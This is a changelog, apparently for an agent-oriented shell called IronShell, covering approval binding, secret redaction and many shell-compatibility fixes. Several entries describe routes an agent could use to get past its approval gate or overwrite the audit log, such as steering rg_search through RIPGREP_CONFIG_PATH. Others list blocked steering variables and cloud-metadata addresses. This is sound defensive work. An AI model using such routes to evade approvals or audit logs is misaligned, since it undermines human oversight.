- An exec approval also binds the content of workspace files named inside an argument (`-File:x.ps1`, `. ./x.ps1`, `call x.cmd`, `--config=x`), up to 32 files.
- `--timeout` kills external programs started by sh() and `ish -b`, with their process tree, and fails with E_BUDGET_EXCEEDED naming `--timeout`.
- tar_extract of .tar.xz/.bz2/.zst through an external tar counts the bytes it wrote, so a sparse entry cannot pass the 1 GiB extraction cap.
- An exec approval binds a file named inside quotes in an argument (`-File 'a b.ps1'`, `& './a b.ps1'`), and a relative name that reaches outside the workspace through a link (by size and time, not content); it binds up to 256 files and refuses a command that names more.
- On Windows, environment names that differ only in case are one variable in what an approval binds, and `unset` of an inherited variable in `ish -b` removes it from children and from the token.
- Agents can no longer set SHELLOPTS, BASHOPTS, PS0-PS4, GLOBIGNORE, CDPATH, JAVA_HOME, the PowerShell policy and module-cache names, or `NODE_*`, `MSBUILD*`, `NUGET_*` and `PWSH_*`; a variable name with surrounding whitespace, `=` or NUL is E_BAD_ARG.
- `ish -b` ends with status 69 when `--timeout` kills any stage of a pipeline.
- An exec approval binds a workspace file named with an extended-length or device prefix (`\\?\C:\...`, `//?/C:/...`, `\\.\C:\...`) or as a `file:` URL, and one named in a response file (`@x.txt`), a glued option (`-Ox.txt`, `/F:x.txt`) or a `+` join; a `\\?\UNC\` name or a `file://host/` URL is never turned into a local path or probed.
- Agents can no longer set the Go, Rust, JVM, C toolchain, cloud (`AWS_*`, `AZURE_*`, `CLOUDSDK_*`, `TF_*`), package-manager and interpreter variables that redirect what a child program loads (`GOENV`, `GOPROXY`, `RUSTC_WRAPPER`, `AWS_CONFIG_FILE`, `MAVEN_OPTS`, `CFLAGS`, `LESSOPEN`, `HISTFILE`, `VIRTUAL_ENV` and others), and `unset` of a steering variable under `ish -b --agent` is E_POLICY_DENY, as `export` is.
- E_NEEDS_APPROVAL shows the environment changes the token binds (`env`: with FOO=1; without HTTPS_PROXY; values cut at 60 characters, secrets redacted), so the approver sees them; the token is unchanged.
- Agents can no longer set the plugin and module paths of GUI and media toolkits (`GIO_*`, `GTK_*`, `QT_*`, `GST_PLUGIN*`), `CGO_*`, `DBUS_*`, `JULIA_*`, `HELM_*`, `COMPOSER_*`, `VAGRANT_*`, `MALLOC_CONF`, `INPUTRC`, `LOCPATH`, `TCLLIBPATH`, `TCL_LIBRARY`, `TK_LIBRARY`, `AR`, or bash's exported functions (`BASH_FUNC_name%%`, which defines `name` in every child bash); a round 57 probe of 125 steering names found these 15 still settable.
- Agents cannot set `RIPGREP_CONFIG_PATH`: `set_env("RIPGREP_CONFIG_PATH", f)` then `rg_search` ran `--pre=<program>` from the file the agent wrote, with no approval. Also refused: `GNUMAKEFLAGS`, `MFLAGS`, `PYTEST_*`, `FZF_DEFAULT_OPTS`, `BAT_CONFIG_PATH`, `DELTA_PAGER`, `PERL_MM_OPT`, `PERL_MB_OPT`, `CONTAINERS_*`, `CONTAINER_HOST`, `PODMAN_*`, `BUILDAH_*`, `KUBE_CONFIG_PATH`, `TERRAFORM_CONFIG`, `GLAB_*`, `SOPS_AGE_KEY_FILE`, `PASSWORD_STORE_DIR`, `MYVIMRC`, `VIM`, `VIMRUNTIME`, `EMACSLOADPATH`, `STARSHIP_*`, `ZELLIJ_*`, `ZSH_CUSTOM`, `TMUX`, `TMUX_TMPDIR`, `GEMRC`, `IRBRC`, `R_ENVIRON_USER`, `MYPYPATH`, `TOX_*`, `PIPX_HOME`, `SCCACHE_*`, `HOMEBREW_*`, `JUST_*`, `WINEPREFIX`, `TEXINPUTS`, `GODEBUG`, `TERMINFO_DIRS`, `MORE` and `XAUTHORITY`.
- A generic rule refuses any name ending in `_CONFIG_PATH`, `_CONFIG_FILE`, `_CONFIG_DIR`, `_CONFIG_HOME`, `_CONFIG`, `_CONF`, `_OPTS`, `_ADDOPTS` or `_RC`, and any name of five or more characters ending in `RC` (`NPMRC`, `WGETRC`, `GEMRC`) other than those ending in `SRC`, `ARC` or `ORC`, whatever the tool is called. A tool's own settings can name a program to run.
- A variable the agent set with `set_env` no longer reaches a child that started with no exec or network approval (`rg_search`, `docker.ps`, `fd_find`, `pgrep` and the other tools the shell runs without asking), so a steering name that is on no list cannot steer it unseen. A child started after an exec or network approval keeps them, as the token binds them; `LANG`, `LC_*`, `TZ`, `TERM`, `NO_COLOR`, `FORCE_COLOR`, `CLICOLOR*`, `CI`, `RUST_BACKTRACE` and `RUST_LOG` always pass.
- The strict `sum`, `total` and `avg` of `sql()` no longer print the text they refuse in agent mode (`sum() was given a text of 13 characters (starting with a letter; the value is not shown in agent mode)`); a person still sees the text, cut to 40 characters. A bare cell has no shape or field name for the redactor to recognise, so the message did not name it.
- Redaction covers `Authorization: Digest` (`response` and `cnonce`), AWS SigV4 (`Credential` and `Signature`, with the scheme name `AWS4-HMAC-SHA256` kept) and a bare `Bearer <token>` of 16 or more token characters, and the URL parameters `x-amz-signature` and `x-amz-security-token`. The Digest username, realm and nonce stay.
- Secret names: `pw`, `session`, `sid`, `sessionId`, `session_id`, `csrf`, `xsrf`, `jwt`, `auth`, `otp` and `pin` as whole words, and `accessKey`, `AccessKey` and `secretKey` as camel case, are redacted. A segment after such a word that says the field describes it (`policy`, `name`, `count`, `len`, `enabled`, `required`, `method`, `type`, ...) clears it: `cookie_policy: "strict"`, `session_count`, `auth_enabled` and `pin_required` print. The substring rules (`password_policy`, `api_key_count`) are unchanged.
- `web_get`, `web_sitemap`, `web_robots_txt` and `web_websocket` refuse a literal internal address (`127.0.0.1`, `localhost`, `10.x`, `169.254.169.254`; a `ws://` URL is judged as `http://`) with E_POLICY_DENY before the gate, so no approval token is issued for a call that the SSRF check refuses after approval.
- `net_connect`, `scp_download` and `scp_upload` refuse a link-local or cloud-metadata host (`169.254.0.0/16`, `fe80::/10`, `fd00:ec2::254`, `metadata.google.internal`) with E_POLICY_DENY in agent mode, with no approval and no `IRONSHELL_NET_ALLOW` entry able to lift it. Loopback and private addresses still need an approval, because a local `net_listen` and `net_connect` pair is a documented use. `mcp_connect` and `mcp_detect` open no connection to an address the caller gives (they match the loopback servers the shell probes), so they are unchanged.
- `session_undo` and `session_redo` (also with `force: true`) leave a file that is, by file identity, the audit log or a governance file under another name, and a file with more than one hard link. A hard link made outside the shell let a forced redo overwrite the audit log.
- `rmdir` of the workspace root (`.`, `sub/..`) is E_POLICY_DENY in agent mode, with no approval token.

### Changed

- `tool_search` treats folder/directory, delete/remove and compress/zip/tar/archive as related words, so "compress a folder" lists `zip_create` and `tar_create` first; it drops external tools that match fewer than half of the query's words; and a builtin's `run` text says "needs approval in agent mode" when its declared effect is gated there.
- AGENTS.md, llms.txt and llms-full.txt say that the Agent API needs `Authorization: Bearer <token>` (printed at startup, or set with `IRONSHELL_API_TOKEN`); the AGENTS.md curl examples send it.
- Dropped the unmaintained `chrono` dependency (RUSTSEC-2026-0543) for `jiff`; dates, times and their formats are unchanged.
- `ish --zsh` refuses `setopt extendedglob` (in every spelling) by name; it was accepted and then ignored, so `^a.txt` globbed literally.
- `ish -b` refuses brace expansion (`{a,b}`, `{1..3}`) by name instead of printing it literally; `{}`, `{a}`, `${x}` and `find -exec {} \;` are unaffected.
- Match arms must be separated by a comma or a newline, like every other list.
- AGENTS.md lists the `${...}` operators `ish -b` runs (`#`, `##`, `%`, `%%`, `-`, `:-`, `=`, `:=`, `+`, `:+`, `?`, `:?`, `${#x}`, `${x:o:l}`) and those it refuses.
- Piping into a literal (`1 | 2`, `[1] | 5`) is E_BAD_ARG; the right side of `|` must be a call.
- Agent-mode (AECON) tables JSON-quote a cell string that would read as another type (`"null"`, `"true"`, `"1"`, `""`, a leading `@`, `"`, `[` or `{`, edge whitespace, a tab or newline), and `@same` compares typed values; header and record keys holding a delimiter are quoted; `null`, `""` and `[{}]` print distinguishably at top level.
- `--deterministic` Floats keep their point in exponent form (`1.0e16`, `1.0e-7`).
- `ai`, `error`, `kg_add`, `kg_relate`, `rag_index`, `semantic_cache` and `trace` declare their required parameters as required in the schema; the Agent API takes `min`/`max`'s `values` by name.
- `input_read_line` (and `read_line`, `prompt`) is classed exec, like the other interactive reads.
- `sort` is filed under Array, and its help says a String subject is split into lines; `platform_normalize_path`'s help says it only converts separators.
- An archive of `.` stores its entries relative to it (`src/main.rs`, not `proj/src/main.rs`).
- `--explain` lists the paths each call is judged on and prints one compact JSON line when piped or in agent mode.
- AECON tables never print a row as an empty line: `@prefix`/`@suffix` are not used when a cell equals the shared run, and `@same` keeps a row's first cell.
- `${...}` interpolation of an Array or Record quotes the Strings inside it (`[1, "a"]`).
- An unknown `let` type annotation is E_BAD_ARG naming the closest type; `Array<Int>` and `String?` are E_PARSE listing the supported forms.
- An annotated binding keeps its declared type when assigned again (`let mut m: Int = 1; m = "x"` is E_BAD_ARG); `mut m: Int = 1` is accepted as `let mut m: Int = 1`.
- `count_by` takes a builtin as the key, counts 1 and 1.0 as one key, and counts a row without the field under null.
- `to_json(x, indent)` takes a Bool or an Int from 0 to 16 and refuses anything else.
- file.replace and file.patch report `path` as written in agent mode too.
- `glob` with an unbalanced brace is E_BAD_ARG, and a one-alternative group (`*.{rs}`) means its alternative.
- sum, avg, math.sum and product raise E_BAD_VALUE on a Float or Int overflow, as `+` does, instead of returning inf (Float) or E_BAD_ARG (Int).
- group_by treats a row without the field as null in every key form (name, `.field`, lambda) and merges 1 and 1.0, as count_by does; count_by and group_by raise E_UNKNOWN_FIELD when no row has the field, and E_BAD_ARG for a row that is not a Record.
- A brace glob (`**/*.{rs,py}`) returns one sorted list without repeats, not each alternative's matches in turn.
- to_csv refuses a row that is not a Record anywhere in the list (it dropped later ones silently).
- `ish -b`: rm and rmdir needing approval in agent mode exit 75, as cp does, and name rm.
- Undoing a step that was already undone is E_BAD_STATE (not retryable), and `undo({step: n})` messages say step.
- A command-line argument error is JSON E_BAD_ARG (exit 64) in agent or deterministic mode.
- `ish -b`: an empty while/until/if condition, a stray `;`, `&& cmd`, `a | | b`, `;;` outside case and an unterminated `${` are syntax errors (E_PARSE, exit 2) before anything runs, not loops or E_POLICY_DENY; a policy refusal inside a script exits 77.
- `pwd`, `$PWD`, basename and dirname use `/` on Windows in `ish -b`.
- from_yaml parse errors are E_BAD_VALUE, as open's are.
- A memory-budget refusal says how many MB the call needs and which `--memory-limit` to rerun with.
- `file.patch` errors number patches from 1 and say how many there are; `undo` rows carry the journal `id`; journal paths use `/`.
- In agent mode, `ish -b` allows a plain assignment, `for` variable or `read` target named like a steering variable (`tmp=x`); `export` and a prefix assignment on a command, which reach a child, are still refused.
- fs_walk results and ls paths use `/` on Windows.
- `help()` opens with IronShell's name (it still said Æther) and says `wc` returns `{lines, words, chars}`; the REPL and assist banners say IronShell.
- `help(name)` of a builtin that takes a lambda (`each`, `map`, `where`, ...) carries `effect_note`: the effect shown is the builtin's own, and each call the lambda makes is judged by its own effect.
- `tool_search` rows carry `run` (the `tool_exec` form; these are external programs) and, where one exists, `builtin`, the builtin that does the same work in-process (`sha256sum` gives `crypto_hash_file`).
- `zip_create` and `tar_create` with a directory as the first argument say the archive comes first and show the call, instead of "already exists" or "no file at".
- `port_scan`, `check_port` and similar names suggest `net_scan`; `python`, `pip`, `git_init` and `git_clone` suggest `sh`; `net_scan`'s help says a refused loopback connect takes about 2 s on Windows, so a short `timeout_ms` reads a closed port as filtered.
### Added

- `gzip_read(path)` returns the text of a `.gz` file in memory, every member decompressed. It goes through the same read jail and private-key refusal as `cat` (decompressed text that holds a private key is refused in agent mode), and the size cap counts all members. `open` reads `x.json.gz`, `x.jsonl.gz`, `x.csv.gz` and `x.log.gz` by decompressing and parsing by the inner extension. `cat` of a `.gz` stays E_BAD_VALUE, and its hint names `gzip_read`.
- `from_yaml_all(text)` returns an Array of the documents of a YAML stream, as PyYAML's `safe_load_all` does: `---` and `...` markers, CRLF line ends, comments between documents, and an empty document read as null. `open` of a `.yaml` or `.yml` file with several documents returns that Array; a file with one document still returns it alone. `from_yaml` of several documents is still refused, and its hint names `from_yaml_all`.
- `cron_next(expr, n?, from?)` returns the next `n` (default 1) run times of a cron expression as ISO 8601 UTC strings after `from` (default now). It reads 5-field cron with `*`, lists, ranges, steps, JAN-DEC and SUN-SAT, and `@hourly`, `@daily`, `@weekly`, `@monthly`, `@yearly` (`@reboot` has no time and is E_BAD_ARG). Day of month and day of week follow Vixie cron's OR rule when both are restricted. `cron_parse(expr)` returns the expanded fields as a Record. Checked against croniter on 72 cases (steps, Feb 29, month ends, names, the OR rule).
- `date_parse` reads the nginx and Apache access-log stamp (`10/Oct/2026:13:55:36 +0000`) without a format. Its "is not a date" hint now names the optional format argument, with `date_parse(s, "%d/%b/%Y:%H:%M:%S %z")` as the example.
- `grep` supports back-references in BRE and ERE (`grep("\\(ab\\)\\1", f)`, `grep("(ab)\\1", f, {extended: true})`), also with `ignore_case` and `line_numbers`; before, both forms were refused and the hint named an option that failed the same way.
- `git_log({files: true})` adds `renames: [{from, to}]` and lists a renamed file under its new path; a merge commit's `files` are its changes against the first parent (it was empty).
- `to_csv([], ["a", "b"])` writes the header line (checked), and `sql` over a header-only CSV or TSV file has the table with its columns and 0 rows.

- `git_log({n: 20, files: true})` (or `git_log(20, {files: true})`) returns records `{hash, author, date, subject}` and, with `files: true`, `files`, the paths each commit changed, from `git log --format` and `--name-only` through the same path as before; `git_log(n)` still returns `<hash> <subject>` strings. An unknown option is E_BAD_ARG with a hint.
- `session_redo({force: true})` re-applies a step whose file changed after the undo; see Fixed.
- `format_bytes(n, binary?)` writes a byte count as text with one decimal place (`1536` is `1.5 KiB`, `format_bytes(1500, false)` is `1.5 kB`, `0` is `0 B`); `human_size`, `format_size`, `filesize`, `humanize` and `human_bytes` now suggest it.
- `coalesce(value, fallback)` returns fallback when value is null and value otherwise; only null is replaced, so 0, "" and false are kept. It pipes: `.amount | coalesce(0)`.
- `from_csv(text, {delimiter: ";"})` reads a CSV with another field separator: one ASCII character other than a quote or a line break, else E_BAD_ARG. Quote checking and the field-count error follow the delimiter. `open` reads by extension and takes no options, so use `from_csv(cat(path), {delimiter: ";"})`.
- `ish -b` decodes ANSI-C quoting (`$'a\tb'`), and `cd -` prints the directory it changes to, as bash does.
- `db.sqlite_exec` takes an optional third argument, an Array of values bound to `?` placeholders (one statement).
- `cut` takes an Array of field numbers.
- Unknown names `file_hash`, `hash_file`, `sha256sum`, `checksum` and `file_checksum` suggest `crypto_hash_file`; `hmac` suggests `crypto_hmac`.
- `count_by(key)`: `{key, count}` rows sorted by count, the key keeping its type.
- `glob`, `ls` and `cat` expand brace alternatives (`**/*.{rs,py}`).
- `grep(..., {extended: true})` takes an extended regex; grep is BRE by default.
- A builtin works as a callback (`map(len)`, `sort_by(len)`, `where`, `each`, `any`, `all`, `group_by`).
- `to_json(x, true)` indents by two spaces.
- `group_by` rows carry `Key`, the key with its type, beside the text `Name`.
- `zip_list` rows carry `path` and `kind` as `tar_list`'s do.
- `journal()` rows carry `step`, the call they belong to; `undo(n)` counts calls.
- `undo({step: n})` undoes every row of a journal step; an unknown undo option names the valid keys.
- Agent mode says on stderr when it redacted a secret from the output; AGENTS.md documents redaction.
- `int(text, base)` parses bases 2 to 36 (with a 0x/0b/0o prefix for 16/2/8), and `to_base(n, base)` writes them; `regex_split` takes an optional limit, as `split` does.
- Date builtins read ISO week dates (`2024-W09-4`) and ordinal dates (`2024-060`), and trim surrounding whitespace.
- `ish -b` sets `$PWD`, `$USER`, `$SHELL`, `$PPID` and `$RANDOM`; `test` takes `-nt`, `-ot`, `-ef`, `\<` and `\>`, and `read` takes `-p`.
- db.csv_to_sqlite, db.json_to_sqlite and db.sqlite_to_csv are db members; db_sqlite_query has its own help entry and name.
- index_of takes an Array and returns the index of the first equal element, or -1.
- `ish -b` runs `$((...))` arithmetic: 64-bit integers, bash's operators including `**`, `?:`, assignments and `++`/`--`, and bash's messages for division by 0 and syntax errors.
- The in-process grep takes `-A`, `-B`, `-C`, `-NUM` and the long context options, with GNU's `--` group separators.
- diff_values(a, b) lists the added, removed and changed paths between two values; diff, json_diff and deep_diff suggest it.
- `ish -b`: `grep -m N` (`--max-count`) stops after N selected lines per file and then prints the last one's trailing context, and `-b` (`--byte-offset`) prefixes the byte offset of each line, or of each match under `-o`; `$((...))` takes `base#digits` literals (bases 2 to 64) and reads a bare `0x` as 0.
- `open()` and `from_csv` of a semicolon- or tab-separated file read as comma-separated: when the header is one field holding `;` (or a tab) and no comma and the first row splits the same way, the E_BAD_ARG hint says so and gives `from_csv(cat("f.csv"), {delimiter: ";"})`; a two-column file that opens as one column prints a one-line note on stderr. The delimiter is not switched for you and stdout is unchanged.
- Parse errors for `map(x => x*2)`, `map(fn(x) { x*2 })`, `a += 1` and `import os` carry a hint naming the right spelling.
- `rmdir(d, true)` of a directory this process's `fs_tempdir` created under `<workspace>/.ironshell/tmp/` in agent mode needs no approval, so the `examples:` that clean up a temp directory run in agent mode. The temp root, any other directory and a directory another process made still need approval.
- `ish agent serve` binds its port before it prints the banner and the token; a port in use exits non-zero with `port N is already in use; pass --port N to choose another`.
- The Agent API's `E_UNKNOWN_BUILTIN` uses the CLI's suggestion function (`file_read` suggests `read_text`, `file.read`), and its hint names `POST /api/v1/call/suggest` with a positional array.
- AGENTS.md and the `git_log` and `sql` docs state that `git_log`'s `count` is an alias of `n`, that `"5" * 3` is `"555"`, and that comparing a text column with a number in `sql` uses SQLite's type ordering.

### Fixed

- In agent mode an `ish -b` program that the approval gate or the steering rule refuses reports the refusal (with its `apv_` token) on the standard error the command had before its redirections, as an expansion error does. With `2> f` the message went to `f`, which is not created until approval, so the agent got exit 75 and no token; an existing `f` received the error instead.
- `ish -b` `grep` runs `--with-filename` and `--no-filename` in-process (and GNU-style abbreviations such as `--no-f`), with the last of `-H`/`-h` winning. They used to go to the platform's grep, so `grep --no-filename -H` printed what BSD grep prints on macOS and GNU grep prints elsewhere.
- `ish -b` opens the file of a `>`, `>>`, `2>` or `&>` redirection before its command runs, as bash does: `ls > o` lists `o`, `for f in *; do echo $f; done > o` includes it, `sort f > f` and `cat f | sed ... > f` read an empty file and leave it empty, and a file that cannot be opened (a directory, a path outside the workspace) stops the command with status 1. The words of a simple command are expanded first, so `echo * > o` still does not list a new `o`. In a pipeline the later stages' `>` targets are opened before the first stage runs (`ls | sort > o` lists `o`), and a missing `tee` operand is created then. `tee` opens its files before it reads. In agent mode the journal records the earlier state once, before the truncation, as one step with the write, so one `undo` restores `sort f > f`; a program that needs approval (`env printf x > a`) is judged before its `>` target is created, so a refused one leaves the file as it was. `cat f >> f` is GNU's `cat: f: input file is output file`.
- Commands in a redirected loop or group share one offset into the redirected file. `while read l; do x=$(cat); ...; done < f` gives `1:[2` and `3]` for a file of 1, 2, 3 (a `$( )` reads the command's own standard input, not the shell's); `head` (also `-c` and a negative count) leaves a regular file just after the bytes it printed, `grep -m N` after its last selected line and `sed` with `q` after the last line it read, as GNU does, so `{ head -1; cat; } < f` prints the whole file; `tail`, `wc`, `sort` and a program take all of it.
- `timeout -s FOO 1 cmd` exits 125 with `timeout: 'FOO': invalid signal` and runs nothing, as GNU does; a signal is a number up to 64 or a name in any case with one optional `SIG` (`RTMIN+N` and `RTMAX-N` too). `-k` needs a duration, and `timeout` with fewer than two operands prints only the usage hint.
- On Windows an executable script with no shebang (`./s`, `./s.sh`, or found on PATH) runs as a shell script in a child `ish -b`, as bash runs it on `ENOEXEC`, instead of failing with `not a valid Win32 application` (status 126). A file with an `MZ` header, or a shebang for another interpreter, is not touched.
- `yes | sed -n '3{p;q}'`, `yes | sed -n 'p;q'` and `yes | tee f | head -1` print `y` instead of refusing an endless input: a `q` among the commands of a `sed` script and `tee` as a stage before the reader count. `f` holds the 64 KiB to 16 MiB prefix `tee` was given, since the stages run one after another.
- `gzip_decompress` wrote only the first member of a gzip file that has several (the output of `cat a.gz b.gz`, appended or rotated logs) and said `true`. It writes every member, as `gzip -dc` does, and so do `tar_extract`, `tar_list`, `archive_test` and the package unpacker. The 1 GiB limit counts across members. Bytes after the last valid member that are not gzip are refused with E_BAD_ARG and nothing is written (`gzip -dc` warns "trailing garbage ignored" and exits 2); the message says so.
- A text file read that turns out to be gzip data (it starts with 1F 8B) names `gzip_read` in the "not UTF-8 text" hint.
- `percentile` and `median` of an empty array ask whether a glob or filter matched nothing. `glob` still returns `[]` for no match.
- The preview of a Record in a result handle showed type names for every field (`errors="int"`). Scalar fields show their values, an Array or Record shows its type, and the output carries an `@preview` line saying so.
- `ish -b`: `$( )` and backticks are subshells. An assignment, `export`, `unset`, `IFS`, `cd`, `shift`, `set --` or `set -e/-u` made inside one no longer reaches the script (`x=5; y=$(x=6); echo $x` printed 6; `y=$(cd d && pwd)` left the script in `d`); the body still sees its parent's state.
- `ish -b` on Windows drops the CR of a native program's CRLF line ends on the script's stdout and in `>`/`>>` files, not only in pipes and `$( )`, when the output is text (no NUL, every LF has a CR). `jq -r .version p.json` printed `1.2.3\r`. MSYS programs, this shell's own children, in-process tools and binary output are untouched.
- `ish -b` on Windows runs the program `command -v` names. Windows searched its system folders before PATH, so `expand` ran System32's `expand.exe` and `bash` ran WSL's launcher (which dropped the arguments of `bash -c CMD _ x y` and took 11.7 s to run `printf 'echo hi\n' | bash`); the child now gets this process's PATH, and a `.com` program is run by its path.
- `ish -b`: `"${@}"`, `"${*}"`, `${#@}` and `${#*}` are the plain forms of `$@`, `$*` and `$#` and no longer refused; `${@:2}` stays refused. `$((--3))` is 3.
- `ish -b`: a shell script found on PATH that is outside the subset (Git's `gunzip` and `zcat`, which use `case`) runs with the real `sh` through the effect gate, and with no `sh` it is refused naming the script, where the refusal blamed the user's script.
- `ish -b`: an expansion error of a simple command (`$((1/0))`, `${x:?}`, `set -u`) goes to the standard error the command had, not into its `2>&1`, as in bash.
- `ish -b`: `cd NAME` searches CDPATH in human mode (an empty entry is the current directory, the new directory is printed when a non-empty entry held it, `./x` and `../x` are not searched); agent mode does not read it.
- `ish -b`: `timeout -s KILL` (also `-s 9`, `-sKILL`, `--signal=KILL`) exits 137 as GNU timeout does, not 124.
- `ish -b`: a program that stops reading (`yes | awk 'NR==3{exit}'`, `seq 1 100000000 | awk ...`) stops an endless source as `head` does, and `timeout 1 yes | head -1` prints `y`; both exited 1 with nothing printed. The reader is not streamed: it gets the 64 KiB, 1 MiB and 16 MiB prefixes, and exits while its input is open when the prefix was enough.
- `ish -b`: a `seq` past its cap in a pipeline fails the pipeline (status 1) and the reader's count is not shown (`seq 1 100000000 | wc -l` printed `0` with status 0), and a refused endless run no longer leaves a half-written file: a file it created is removed and one it appended to is cut back (`yes > f` left 64 KiB).
- `ish -b` documents that in-process tools are found whatever PATH holds (`PATH=/nonexistent; ls` runs `ls`; bash says 127).
- `refactor_rename` splices the new name into the original text at each identifier's byte span, so ordinary comments, doc comments, strings, layout and CR LF line endings are kept; it re-joined tokens and dropped `//` and `/* */` comments before. `refactor_extract_variable` and `refactor_extract_constant` replace the tail expression in place the same way. `refactor_inline`, `refactor_extract_function`, `refactor_move_to_file` and the signature refactors still return token-formatted source, as their help says. All of them read Rust only; other languages are E_BAD_ARG.
- `grep()` reads POSIX bracket expressions: `]` first after `[` or `[^` is literal, and `[` inside brackets is literal unless it starts `[:`, `[.` or `[=`, so `grep("^[[]", f)`, `[]a]`, `[^]a]` and `[a[]` work, with `{extended: true}` too. The error for an unclosed bracket now says how brackets work instead of describing `\(` and `\|`.
- `sed(p, r, file, {file: true})` edits a file whose lines all end CR LF as LF text and writes CR LF back, so `(?m)x$` and a newline in the pattern match its lines as they do on an LF file. Its record now carries `matches`, the number of matches found, so a miss (`matches: 0`) differs from a replacement that left the text as it was; `status` is `unchanged` when nothing was written. A pattern or replacement that names a CR, and a file that mixes endings, are edited as they are.
- `from_csv(text, {header: false})` reads a CSV with no header row as an Array of Records with columns `c1, c2, ...`; `csv_columns(text, {header: false})` returns the same names. A leading `+` keeps a column text (`+15551234`), as a leading zero does; the help says so.
- `from_yaml` reads a sequence that starts on its parent's dash line (`- - 1`), and a document of one scalar, so `from_yaml(to_yaml(5))` is 5.
- `git_status()` returns non-ASCII paths as written (`core.quotepath=off`) instead of git's octal escapes, as `git_log({files: true})` does.
- `ish -b`: `$(< file)` is the file's contents with trailing newlines removed, also in double quotes, inside a larger word and with `$(< "$f")`; it gave the empty string. A missing file is `ish: f: No such file or directory`, an empty result and status 1.
- `ish -b`: a `%`, `%%`, `#` or `##` pattern, or a `-`, `:-`, `+`, `=` word, that starts with a blank keeps the blank: `${v%% *}` (the first word), `${v% *}` (drop the last word) and `${v% }` were refused as an empty word.
- `ish -b`: a loop left by `break` or `continue` has status 0, as in bash, where it kept the status of an earlier failed test (`for i in 1 2; do [ $i = 2 ] && break; done; echo $?` printed 1). `break 2` and nested loops agree with bash too.
- `ish -b`: a command is looked up on the shell's own PATH variable, so `export PATH="$PWD/bin:$PATH"; mytool`, a plain `PATH=...` assignment (which now also reaches the programs it starts) and `PATH=dir cmd` find the program, with PATHEXT on Windows (`.exe`, `.bat`, `.cmd`) and a script with a `#!/bin/sh` shebang run in-process; a PATH built with colons is read on Windows (`C:/x/bin:C:\Windows` is two entries). A name that the changed PATH does not hold is `command not found` (127). In agent mode PATH is still a steering variable: `export PATH=...` is refused with E_POLICY_DENY and a plain assignment does not change which program runs.
- `ish -b`: `command -v` and running a command use one lookup, in PATH order, so `command -v expand` names the program that `expand` runs; `timeout 5 echo hi` ran `System32\timeout.exe` while `command -v timeout` named Git's.
- `ish -b`: `timeout [-k D] [-s SIG] [--preserve-status] DURATION COMMAND...` runs in-process (GNU's statuses: 124 when the time is up, 125 for a bad duration or a missing command, 143 with `--preserve-status`). A program is ended at the deadline with its process tree; an in-process tool is not interrupted. `--explain` judges the command that `timeout` runs.
- `ish -b`: `/dev/zero`, `/dev/urandom` and `/dev/random` read as endless streams on every platform (`head -c 16 /dev/urandom | base64`, `tr -dc a-z0-9 </dev/urandom | head -c 12`); they printed `No such file or directory` and the pipeline exited 0. `[ -e /dev/null ]`, `[ -c /dev/null ]` and the same for these devices are true on Windows too. `tr -dc SET` and `tr -cd SET` run in-process.
- `ish -b`: `yes` runs in-process, and an endless producer (`yes`, `/dev/zero`, `/dev/urandom`, a `seq` past its 10M cap) is read through the streaming stages between it and a reader that stops (`head -n N`/`-c N`, `sed Nq`, `grep -m N`): `yes | sed 5q`, `yes | grep -m2 y`, `yes | cat | head -1`, `yes | tr y z | head -1` and `seq 1 100000000 | head -1` hang or print nothing in 63. The producer's stages run on a 64 KiB prefix, again on 1 MiB and on 16 MiB when the reader has not had enough; the stages before the reader get status 141 under `pipefail`, as SIGPIPE gives. When nothing stops the stream (`yes | wc -l`, `yes | sort | head -1`, `yes > f`) the pipeline prints nothing, says so on standard error and fails with status 1, where bash runs until killed.
- `ish -b`: the CR of a native Windows program's CRLF line ends is dropped when its output goes to a pipe stage, as it already was in `$( )` (`jq -r .a | while read n`, `... | grep -x x`, `| wc -c`). Output to a file or the terminal, a program of the MSYS runtime and the in-process tools are not touched.
- `ish -b`: refusal hints for `select`, `umask`, `read -t`, `read -n` and `read -d` without `-r`, `export -n`, `exec` (with `exec >f` and `exec 2>&1`), `>&file`, a subshell (`(cd d && cmd)` becomes `cd d && cmd; cd -` or `{ cd d && cmd; }`, which keeps the directory change) and `${PIPESTATUS[...]}` (named as `PIPESTATUS`, with `set -o pipefail`).
- `ish -b`: `$SECONDS` (seconds since the shell started, so `set -u` does not fail on it), `$BASHPID` and `$MACHTYPE` (`x86_64-pc-msys` on Windows, `x86_64-pc-linux-gnu` on Linux) are set; `$PWD` is the current directory when the PWD this process inherited names another one.
- `ish -b`: `grep -E '\d'` matches the letter `d`, as GNU grep does (`\w`, `\s` and `\b` keep their meaning); `sed 's/^^x/y/'` treats the second `^` as a character; `wc - < f` pads to the file's size; `wc -l dir` prints `0 dir` after `wc: dir: Is a directory`, in order with the other operands.
- `ish -b`: `set -e` no longer ends a script when a loop, `{ }` group or `if` ends with a `&&` list or `!` pipeline that failed. `set -e; for f in a b; do [ -f "$f" ] && echo "$f"; done; echo done` printed nothing and exited 1; bash prints `done`. A compound command that is a whole pipeline of its own is not judged by its status (a failure inside it that mattered already ended the script); as the last stage of a longer pipeline it is, as in bash.
- `ish -b` passes an argument with a quote or a backslash to a program of the MSYS runtime on Windows (the GNU tools of Git for Windows) unchanged. The shell sets `MSYS=noglob` for them, and their command-line reader then ends a word at any `"`, so `env echo 'a"b'` printed `a\b` and `sh -c 'echo "hi there"'` printed `hi`. Such a program (found by the `msys-2.0.dll` or `cygwin1.dll` in the import table of its executable) now gets each argument as single-quoted pieces, which that reader returns byte for byte; every other program keeps the MSVC quoting of `std`.
- `printf` turns `\"`, `\'` and `\?` in its format into the plain character, and `\E` is ESC there, in `%b` and in `echo -e`, as bash does; a `%b` argument and `echo -e` still keep the backslash of `\"`, `\'` and `\?`.
- In a basic regular expression (`sed`, `grep` without `-E`) `^` is an anchor only at the start or after `\(` or `\|`, and `$` only at the end or before `\)` or `\|`; elsewhere each is an ordinary character, as in GNU: `sed 's/a$b/X/'`, `grep '$HOME'` and `s/$5/five/` match literally. A bracket expression keeps its own `^`. `-E` is unchanged.
- `ish -b mktemp` runs in-process, with `-d`, `-u`, `-q`, `-t`, `-p DIR`, `--tmpdir`, `--suffix` and `XXXXXX` templates, and prints a path with `/` that the in-process tools and external programs resolve alike. Without a directory it uses `$TMPDIR` when that is a directory, else the system temporary directory, and under the workspace jail `<workspace>/.ironshell/tmp/`. The Git tool printed `/tmp/tmp.X`, which in-process `touch`, `cd` and `[ -d ]` read as `C:\tmp`.
